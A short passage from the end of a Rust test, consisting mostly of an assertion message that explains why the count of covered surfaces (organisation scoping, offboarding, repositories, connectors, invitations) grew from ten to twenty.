            "twenty surfaces were declared when `invitations` landed and {} \
             are declared now. Lower is a surface that \
             stopped running — if that is deliberate, say which in the pull \
             request body and move this number. It was ten when this suite \
             landed; six arrived with the organisation going into \
             `filed_where` — the four Placed kinds that read through it and \
             were never asserted, the ledger that reads through \
             `filed_within`, and the three routes into the predicate that are \
             not the path. The seventeenth is `offboarding`, the only one here \
             that asserts about survival, the eighteenth is `repositories`, \
             which is outside that predicate entirely, the nineteenth is \
             `connectors`, where what collided was the name a credential is \
             filed under rather than a row, and the twentieth is \
             `invitations`, where two organisations may hold a live offer to \
             one address",
            COVERED.len()
        );
    }
}
